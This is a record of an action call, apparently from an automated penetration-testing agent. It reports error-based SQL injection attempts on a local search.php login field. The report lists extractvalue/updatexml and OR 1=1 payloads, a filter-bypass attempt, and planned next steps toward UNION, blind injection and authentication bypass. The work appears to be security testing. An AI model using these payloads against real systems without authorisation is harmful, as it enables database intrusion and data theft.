# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 报错型 SQL 注入测试结论\n\n### 测试对象\n- URL: http://127.0.0.1:8080/search.php\n- 方法: POST\n- 参数: username\n\n### Payload 与响应\n\n| # | Payload | 响应大小 | 响应内容 | 判定 |\n|---|---------|----------|----------|------|\n| 1 | `' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))-- ` | 77B | \"some item is filtered!\" | FILTERED |\n| 2 | `' AND updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)-- ` | 77B | \"some item is filtered!\" | FILTERED |\n| 3 | `admin'` | 372B | 正常表单 \"No results\" | 单引号未触发报错 |\n| 4 | `admin' OR 1=1-- ` | 77B | \"some item is filtered!\" | OR 被拦截 |\n| 5 | `admin' /*!50000AND*/ 1=1-- ` | 77B | \"some item is filtered!\" | MySQL版本注释绕过失败 |\n\n### 过滤规则推断\n- 被拦截关键词: `OR`, `AND`, `extractvalue`, `updatexml`\n- 未被拦截: 单引号 `'`\n- 绕过尝试: `/*!50000AND*/` 无效，说明过滤在 HTTP 输入层（非 SQL 解析层）\n\n### 结论\n报错型 SQL 注入（extractvalue/updatexml）路径被应用层输入过滤器阻断，无法直接利用。需切换至 UNION 注入或布尔盲注（可能需绕过相同过滤器）或转向 login.php 认证绕过路径。","identifier":"evidence_error_sqli_filtered","next_movements":[{"id":"test_waf_filter_rules","op":"done"}]}
```

